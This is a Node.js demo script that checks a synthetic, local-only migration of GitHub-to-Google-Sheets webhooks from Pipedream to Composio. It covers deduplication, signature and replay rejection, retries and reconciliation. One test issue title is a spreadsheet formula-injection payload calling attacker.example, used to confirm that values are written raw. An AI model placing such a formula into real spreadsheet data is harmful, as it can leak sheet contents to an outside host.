import { mkdtempSync, mkdirSync, readFileSync, writeFileSync } from 'node:fs';
import { resolve } from 'node:path';
import assert from 'node:assert/strict';
import { readZip, buildPlan } from '../src/pipedream-export.mjs';
import { Store } from '../src/store.mjs';
import { receive } from '../src/receiver.mjs';
import { runOnce, reconcile } from '../src/worker.mjs';
import { createComposioSheets } from '../src/composio-sheets.mjs';
import { createFakeComposio } from '../src/fake-composio.mjs';
import { importConfirmedRows } from '../src/checkpoint.mjs';
import { route, commitEvent, commit, issueCreated, issueUpdated, triggerDisabled, checkpoint, signed, verify } from '../test/helpers.mjs';

mkdirSync('data', { recursive: true });
const directory = mkdtempSync('data/demo-');
const log = (step, value) => console.log(`${step.padEnd(52)} ${typeof value === 'string' ? value : JSON.stringify(value)}`);

// 1. Read the Pipedream export and derive the Composio plan.
const plan = buildPlan(readZip(readFileSync('pipedream/project_export-proj_demoGh2Sh.zip')));
writeFileSync(`${directory}/migration-plan.json`, JSON.stringify(plan, null, 2) + '\n');
log('Plan from Pipedream export', plan.summary);

const store = new Store(`${directory}/migration.sqlite`);
try {
    store.addRoute(route);

    // 2. Cutover: record the last row Pipedream wrote, so Composio never writes it again.
    log('Import Pipedream checkpoint', importConfirmedRows(store, checkpoint()));

    // 3. Composio deliveries, signed and verified with the real @composio/core verifier.
    const deliver = async (label, envelope, options) => {
        const result = await receive({ store, verify, ...signed(envelope, options) });
        log(label, `${result.code} ${result.body.status}${result.body.reason ? ` (${result.body.reason})` : ''}`);
        return result;
    };
    const commitA = commitEvent();
    const commitB = commit('b7e3a1c5d9f0e2a4c6b8d0f1e3a5c7b9d1f3e5a7', 'Retry payment webhook on 502');
    const commitC = commit('c0ffee1234567890abcdef1234567890abcdef12', 'Bump checkout SDK');
    const alreadyInSheet = commit(checkpoint().rows[0].sha, checkpoint().rows[0].message);
    alreadyInSheet.data.timestamp = checkpoint().rows[0].committedAt;
    alreadyInSheet.data.author = checkpoint().rows[0].author;
    const formula = issueCreated();
    formula.id = 'msg_demo_issue_formula';
    Object.assign(formula.data, { number: 129, title: '=IMPORTXML("https://attacker.example","//a")',
        html_url: `https://github.com/${route.repo}/issues/129`, updated_at: '2026-12-01T11:05:00Z' });
    const unknown = commitEvent();
    unknown.id = 'msg_demo_unknown';
    unknown.metadata.trigger_id = 'ti_notConfigured';
    const tampered = signed(commitEvent());
    tampered.raw = Buffer.from(tampered.raw.toString().replace('maya-dev', 'mallory'));

    const results = {
        commitA: (await deliver('Commit A delivered', commitA)).body.status,
        redelivery: (await deliver('Commit A redelivered (same webhook-id)', commitA)).body.status,
        pipedreamOverlap: (await deliver('Commit Pipedream already wrote (new webhook-id)', alreadyInSheet)).body.status,
        commitB: (await deliver('Commit B delivered', commitB)).body.status,
        commitC: (await deliver('Commit C delivered', commitC)).body.status,
        issueCreated: (await deliver('Issue #128 created', issueCreated())).body.status,
        issueClosed: (await deliver('Issue #128 closed (11:30)', issueUpdated())).body.status,
        issueLate: (await deliver('Older #128 update arrives late (11:15)',
            issueUpdated({ state: 'open', updatedAt: '2026-12-01T11:15:00Z', title: 'Checkout total off by 1c' }))).body.status,
        formulaTitle: (await deliver('Issue #129 with a formula as its title', formula)).body.status,
        unknownTrigger: (await deliver('Unknown trigger instance', unknown)).body.status,
        tampered: (await receive({ store, verify, ...tampered })).code,
        stale: (await receive({ store, verify, ...signed(issueUpdated({ updatedAt: '2026-12-01T11:40:00Z' }), { ageSeconds: 600 }) })).code,
        triggerDisabled: (await deliver('composio.trigger.disabled notice', triggerDisabled())).body.status
    };
    log('Tampered body', `${results.tampered} rejected`);
    log('Signed 10 minutes ago (replay)', `${results.stale} rejected`);

    // 4. Worker: Composio Google Sheets tool calls against an in-memory sheet.
    const fake = createFakeComposio({ behaviors: {
        [`commit:${route.repo}@${commitB.data.id}`]: ['rate_limit'],
        [`commit:${route.repo}@${commitC.data.id}`]: ['write_then_hang']
    } });
    const sheets = await createComposioSheets({ composio: fake });
    let clock = Date.now();
    const now = () => clock;
    const outcomes = [];
    for (let pass = 0; pass < 2; pass++) {
        let result;
        while ((result = await runOnce({ store, sheets, now, timeoutMs: 50, leaseMs: 100 }))) {
            outcomes.push(result);
            log(`Worker ${result.eventKey.slice(0, 44)}`, `${result.status}${result.error ? ` (${result.error})` : ''}`);
        }
        clock += 3000; // let the rate-limit backoff elapse
    }

    // 5. Reconcile the uncertain append by looking for its event key in the sheet.
    const reconciled = await reconcile({ store, sheets, now });
    for (const r of reconciled) log(`Reconcile ${r.eventKey.slice(0, 41)}`, r.outcome);

    const state = store.inspect();
    const sheetRows = Object.fromEntries([...fake.sheets].map(([key, rows]) => [key.split('/')[1], rows]));
    const appendCalls = fake.calls.filter(c => c.slug === 'GOOGLESHEETS_SPREADSHEETS_VALUES_APPEND');

    assert.equal(results.redelivery, 'duplicate');
    assert.equal(results.pipedreamOverlap, 'duplicate_event');
    assert.equal(results.unknownTrigger, 'quarantined');
    assert.equal(results.tampered, 401);
    assert.equal(results.stale, 401);
    assert.equal(sheetRows.Commits.length, 3, 'A, B and C once each; the Pipedream row is not rewritten');
    assert.equal(sheetRows.Issues.length, 4);
    assert.equal(state.issues.find(i => i.number === 128).state, 'closed', 'late event must not reopen the snapshot');
    assert.ok(state.outbox.every(job => job.status === 'written'));
    assert.ok(appendCalls.every(c => c.body.arguments.valueInputOption === 'RAW' && c.body.version === sheets.version));

    const report = {
        validation: 'synthetic-local-only', realProviderRequests: 0,
        webhookVerification: '@composio/core triggers.parse with verifySecret (real SDK, local)',
        googlesheetsVersionPinned: sheets.version, argumentNames: sheets.argumentNames,
        plan: plan.summary, deliveries: results,
        workerOutcomes: outcomes.map(({ eventKey, status, error }) => ({ eventKey, status, ...(error ? { error } : {}) })),
        reconciled, appendCalls: appendCalls.length,
        finalStatuses: state.outbox.map(job => ({ eventKey: job.event_key, status: job.status, note: job.last_error })),
        quarantine: state.quarantine.map(q => q.reason), alerts: state.alerts.map(a => a.type),
        sheet: sheetRows,
        note: 'No Composio, GitHub, Google or Pipedream account was used. The export is synthetic.'
    };
    writeFileSync(`${directory}/report.json`, JSON.stringify(report, null, 2) + '\n');
    console.log(`\nSheet after migration:\n${Object.entries(sheetRows).map(([tab, rows]) =>
        `  ${tab}\n${rows.map(r => `    ${r.slice(0, 5).join(' | ')}`).join('\n')}`).join('\n')}`);
    console.log(`\nAll checks passed. Report and database: ${resolve(directory)}`);
    console.log(`View them: DATABASE_PATH=${directory}/migration.sqlite npm run dashboard`);
} finally { store.close(); }
